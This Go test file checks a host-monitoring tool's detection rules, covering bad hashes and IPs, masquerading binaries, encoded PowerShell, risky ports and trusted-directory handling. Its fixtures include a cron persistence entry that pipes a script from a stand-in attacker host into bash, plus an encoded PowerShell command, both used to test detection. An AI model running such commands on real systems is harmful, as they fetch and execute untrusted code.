package rules

import (
	"strings"
	"testing"

	"netvigil/internal/intel"
	"netvigil/internal/score"
)

func TestHeuristicRulesAndIntel(t *testing.T) {
	db := intel.NewDatabase()
	badHash := strings.Repeat("e", 64)
	db.ParseFeed("sha256", "MalwareBazaar", []byte(badHash+"\n"))
	db.ParseFeed("ip", "Feodo", []byte("198.51.100.99\n"))

	procs := []Process{
		{PID: 100, PPID: 1, Name: "bad.exe", ExePath: "/tmp/bad.exe", SHA256: badHash},
		{PID: 200, PPID: 1, Name: "svchost.exe", ExePath: `C:\Users\Public\svchost.exe`},
		{PID: 300, PPID: 1, Name: "WINWORD.EXE", ExePath: `C:\Program Files\Microsoft Office\WINWORD.EXE`, Signed: true, Signer: "Microsoft Corporation"},
		{PID: 301, PPID: 300, Name: "powershell.exe", ExePath: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CmdLine: "powershell.exe -enc SQBFAFgA"},
		{PID: 400, PPID: 1, Name: "beacon", ExePath: "/usr/local/bin/beacon"},
	}
	sockets := []Socket{
		{Protocol: "tcp", LocalIP: "192.168.1.50", LocalPort: 54321, RemoteIP: "198.51.100.99", RemotePort: 443, State: "ESTABLISHED", PID: 400, ProcessName: "beacon"},
		{Protocol: "tcp", LocalIP: "0.0.0.0", LocalPort: 2375, State: "LISTEN", PID: 400, ProcessName: "dockerd"},
		{Protocol: "tcp", LocalIP: "127.0.0.1", LocalPort: 6379, State: "LISTEN", PID: 400, ProcessName: "redis-server"},
	}
	persistence := []Persistence{
		{Kind: "cron", Name: "evil", Source: "/etc/cron.d/evil", Command: "curl http://evil.example/a.sh | bash"},
	}

	findings := EvaluateLocal(procs, sockets, persistence, db)
	if len(findings) < 6 {
		t.Fatalf("expected at least 6 findings, got %d", len(findings))
	}

	hasCode := func(code string) bool {
		for _, f := range findings {
			for _, s := range f.Signals {
				if s.Code == code {
					return true
				}
			}
		}
		return false
	}
	for _, want := range []string{"known_bad_hash", "known_bad_ip", "masquerading_system_binary", "encoded_powershell", "unusual_parent_child", "risky_exposed_port", "pipe_to_shell"} {
		if !hasCode(want) {
			t.Errorf("expected signal %q in findings", want)
		}
	}
	if findings[0].Severity != score.SeverityCritical {
		t.Errorf("expected top finding to be CRITICAL, got %s", findings[0].Severity)
	}
}

func TestContextAwareUserLaunchedAndTrustedDevDirs(t *testing.T) {
	db := intel.NewDatabase()
	badHash := strings.Repeat("d", 64)
	db.ParseFeed("sha256", "MalwareBazaar", []byte(badHash+"\n"))

	procs := []Process{
		{PID: 10, PPID: 1, Name: "explorer.exe", ExePath: `C:\Windows\explorer.exe`, Signed: true, Signer: "Microsoft Corporation"},
		{
			PID: 20, PPID: 10, Name: "friendtool.exe",
			ExePath: `C:\Users\[UserName]\Downloads\friendtool.exe`,
			MOTW:    &score.MOTWInfo{ZoneID: 3, ZoneName: "Internet", HostURL: "https://example.com/friendtool.exe"},
		},
		{PID: 30, PPID: 10, Name: "myserver.exe", ExePath: `C:\Users\[UserName]\source\repos\myproj\tmp\myserver.exe`},
		{PID: 40, PPID: 10, Name: "compromised.exe", ExePath: `C:\Users\[UserName]\source\repos\myproj\compromised.exe`, SHA256: badHash},
	}
	sockets := []Socket{
		{Protocol: "tcp", LocalIP: "0.0.0.0", LocalPort: 6379, State: "LISTEN", PID: 30, ProcessName: "myserver.exe"},
	}

	findings := EvaluateLocalWithOptions(procs, sockets, nil, db, EvalOptions{
		TrustedDirs: []string{`C:\Users\[UserName]\source\repos`},
	})

	var foundFriend, foundCleanDev, foundBadDev, foundLanPort bool
	for _, f := range findings {
		if f.Target.PID == 20 {
			foundFriend = true
			if f.Severity == score.SeverityHigh || f.Severity == score.SeverityCritical {
				t.Errorf("interactive user-launched friend app should be Medium/Low, got %s (score %d)", f.Severity, f.Score)
			}
			if !strings.Contains(f.Title, "Unverified user-launched app") {
				t.Errorf("expected friendly title, got %q", f.Title)
			}
			if f.Provenance == nil || f.Provenance.MOTW == nil || f.Provenance.MOTW.HostURL != "https://example.com/friendtool.exe" {
				t.Errorf("expected MOTW provenance on friend app finding")
			}
		}
		if f.Category == "process" && f.Target.PID == 30 {
			foundCleanDev = true
		}
		if f.Category == "process" && f.Target.PID == 40 && f.Severity == score.SeverityCritical {
			foundBadDev = true
		}
		if f.Category == "network" && f.Target.Port == 6379 {
			foundLanPort = true
		}
	}
	if !foundFriend {
		t.Error("expected finding for unsigned Downloads friend app")
	}
	if foundCleanDev {
		t.Error("clean unsigned dev binary in trusted dev dir should not generate a process finding")
	}
	if !foundBadDev {
		t.Error("known-bad hash inside trusted dev dir MUST still alert as CRITICAL")
	}
	if !foundLanPort {
		t.Error("risky LAN-exposed listener from trusted dev dir MUST still alert")
	}
}
